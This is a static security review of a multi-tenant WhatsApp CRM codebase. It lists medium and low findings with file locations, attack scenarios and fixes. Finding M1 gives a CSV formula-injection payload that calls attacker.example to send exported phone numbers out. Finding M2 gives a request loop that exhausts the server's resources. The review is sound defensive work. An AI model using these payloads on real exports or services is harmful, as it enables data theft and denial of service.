# Security and tenant isolation review

Date: 2026-12-31. Branch: `rebrand/fgito-wacrm`. Static review only; no code changed, no database touched.

## Result

| Severity | Count |
|---|---|
| Critical | 0 |
| High | 0 |
| Medium | 5 |
| Low | 10 |

No path was found by which one account can read or change another account's data. That covers RLS policies, `SECURITY DEFINER` functions, service-role queries in API routes, automation and flow engines, storage and the public API. It rests on reading the SQL and code, not on a live two-tenant test. No SSRF, XSS or webhook-signature bypass was found either. The medium findings matter mostly once the product is sold to customers who do not trust each other.

"Verified" means the whole path was read. "Suspected" means part of it was not.

## Medium

### M1. CSV formula injection in the broadcast export
- **Where:** `src/app/(dashboard)/broadcasts/[id]/page.tsx:138` (`toCsv`), used at `:233`. Name source: `src/app/api/whatsapp/webhook/route.ts:1320` (`findOrCreateContact`).
- **Scenario:** Anyone who messages the business sets their WhatsApp profile name to `=HYPERLINK("https://attacker.example/?d="&B2,"Open")`. That becomes the contact name. A user exports the broadcast results and opens the file in Excel. The cell runs as a formula and can send other cells, such as phone numbers, to the attacker. Quoting does not stop this.
- **Fix:** In `escape`, prefix `'` to any value that starts with `=`, `@`, tab or CR, and to values starting with `+` or `-` that are not plain numbers or phone numbers.
- **Verified.** Not tested in a spreadsheet.
- **Fixed** in d7a8774 and the commit that added this line (`src/lib/csv/escape.ts`), which also covers cells that start after `;`, tab or newline, and full-width signs. Still not tested in a spreadsheet.

### M2. Unauthenticated webhook verification decrypts every tenant's token
- **Where:** `src/app/api/whatsapp/webhook/route.ts:181-209`.
- **Scenario:** Anyone sends `GET /api/whatsapp/webhook?hub.mode=subscribe&hub.verify_token=x&hub.challenge=y` in a loop. Each request loads every `whatsapp_config` row and decrypts each token. There is no rate limit. Cost grows with the number of customers, so a small request stream can slow the service for all of them. The default row cap (1000) would also stop later tenants from verifying.
- **Fix:** Use one platform-level verify token from the environment, or store an indexed hash of each token and look up one row. Add an IP rate limit.
- **Verified.**

### M3. Dashboard broadcast route has no recipient cap
- **Where:** `src/app/api/whatsapp/broadcast/route.ts:98-108`, send loop at `:171`.
- **Scenario:** An agent posts 100,000 recipients. One request then sends them one at a time inside the request handler, holding a worker for hours. The rate limit (60 requests a minute) limits requests, not recipients. The public API path caps at 1000 (`src/lib/whatsapp/broadcast-core.ts:81`).
- **Fix:** Apply the same cap here, and later move delivery to a queue.
- **Verified.** A body size limit at a proxy would reduce it; none is configured in the repo.

### M4. Rate limiting does not hold for a multi-customer service
- **Where:** `src/lib/rate-limit.ts:49` (in-process `Map`), `src/lib/auth/api-context.ts:97` (keyed per API key).
- **Scenario:**
  - With two or more app instances, or after a restart, the limits multiply or reset.
  - A tenant creates many API keys and gets 120 requests a minute for each.
  - Requests with invalid keys are never throttled and each one costs a database lookup.
  - The media proxy, webhook, and the flow, automation and contact routes have no limit.
  - Without `TRUSTED_CLIENT_IP_HEADER` and a proxy that sets the header, the IP used for invitation limits can be spoofed.
- **Fix:** Move counters to a shared store (Redis or Postgres). Limit by `account_id` as well as by key. Limit failed authentication by IP. Require a trusted IP header in production.
- **Verified** for the keying and storage. The list of unlimited routes comes from a search for `checkRateLimit`.

### M5. Account admins can update any column of their account row
- **Where:** `supabase/migrations/017_account_sharing.sql:633-635` (`accounts_update`). Migration 047 protects only the identity columns.
- **Scenario:** An admin calls PostgREST directly with the anon key and their own token. No column that exists today gives much (name, currency). When you add `plan`, `seat_limit`, `subscription_status` or `suspended`, every customer can set them.
- **Fix:** Before adding billing, `REVOKE UPDATE ON accounts FROM authenticated` and `GRANT UPDATE (name, default_currency, ...)`, or keep billing data in a table only the service role can write. Add a length check on `name`.
- **Verified.**

## Low

| # | Where | Scenario | Fix | Status |
|---|---|---|---|---|
| L1 | `017_account_sharing.sql:614`; trigger in `055` | A user can change their own `profiles.email` through PostgREST, and admins then see the false address in the members list. `beta_features` is also self-editable; nothing server-side gates on it today. | Block both columns in `enforce_profile_privilege_columns`. | Verified |
| L2 | `026_api_keys.sql:68-69` | Every member, viewers included, can read `api_keys.key_hash`. Keys are high-entropy, so cracking is not realistic. | Column grants without `key_hash`, as migration 074 does for other secrets. | Verified |
| L3 | `src/lib/ai/providers/openai-compatible.ts:22-29,108` | `AI_PROVIDER_ALLOWED_PRIVATE_HOSTS` applies to every tenant. If you allow an internal model host, any customer can point their AI settings at it, on any port and path ending in `/chat/completions`. | Leave it empty in the hosted service, or ignore it in SaaS mode. | Verified |
| L4 | `src/app/api/ai/knowledge/route.ts`; contacts and storage uploads | No per-account size or count quota. One customer can fill the database or storage. | Add plan quotas and a maximum document length. | Verified for knowledge; suspected for storage |
| L5 | `017_account_sharing.sql:537-541` | The `broadcast_recipients` policy checks the broadcast's account, not the contact's. An agent who knows another account's contact UUID can link it. RLS hides that contact on resume, so no data leaks. Migration 072 does not cover this link. | Add a same-account trigger, as in 072. Check the other single-column links. | Verified for this table |
| L6 | `src/lib/storage/media-access.ts:24-43` | Older files stored under a user folder belong to whatever account that user is in now. A removed member keeps access to them and the old account loses it. | Move the files to account folders and drop the user-folder rule. | Verified |
| L7 | e.g. `src/app/api/automations/route.ts:26`, `automations/[id]/route.ts:58,143,176`, `automations/[id]/duplicate/route.ts:40` | Raw database error messages reach the client and reveal schema and constraint names. | Log them; return a generic message. | Verified |
| L8 | `047_account_membership_integrity.sql:258` | An invitation link is not tied to an email address. Whoever gets a forwarded link joins with the invited role. | Optionally bind the invitation to an email and check it on redeem. | Verified |
| L9 | `src/lib/whatsapp/encryption.ts:134,153` | Legacy CBC values are still accepted without authentication, and GCM values are not bound to their account. Using either needs database write access. | Run `scripts/reencrypt-secrets.mts`, remove CBC, add the account id as AAD. | Verified |
| L10 | `next.config.ts:38-62` | The CSP is report-only and allows `unsafe-inline` and `unsafe-eval`, so it would not contain an XSS. | Enforce a nonce-based policy without `unsafe-eval`. | Verified |

## Not covered

- **Live behaviour:** no requests sent, no two-tenant test, no check that the deployed database matches the migrations.
- **Hosted Supabase settings:** email confirmation, signup restrictions, password rules, auth rate limits, Realtime settings and bucket settings changed outside migrations. `supabase/config.toml` does not set them for production.
- **Secrets:** `.env.local` was not read. Git history was not scanned for secrets.
- **Dependencies:** no `npm audit` or licence check.
- **Code not reviewed line by line:** React client components and pages (only searched for HTML sinks, links, Realtime channels and CSV export), test files, `mcp-server/` (skimmed), Docker files (skimmed), `messages/*.json` beyond their use in `dangerouslySetInnerHTML`.
- **Deployment:** reverse proxy, TLS, body size limits, logging and backups.
- **SaaS features not built yet:** billing, platform admin, tenant suspension and deletion, data export.
- **Privacy and legal:** GDPR or DPDP obligations and Meta platform policy.

## Tests

`npm test`: 2039 passed, 2 failed (2041). The failures are `src/i18n/icu-safety.test.ts` (a translated-string usage rule) and `src/app/api/ai/usage/route.test.ts` (a 5-second timeout). The timeout looks like machine speed. The first was not investigated; it is worth a check because it guards raw-HTML strings.
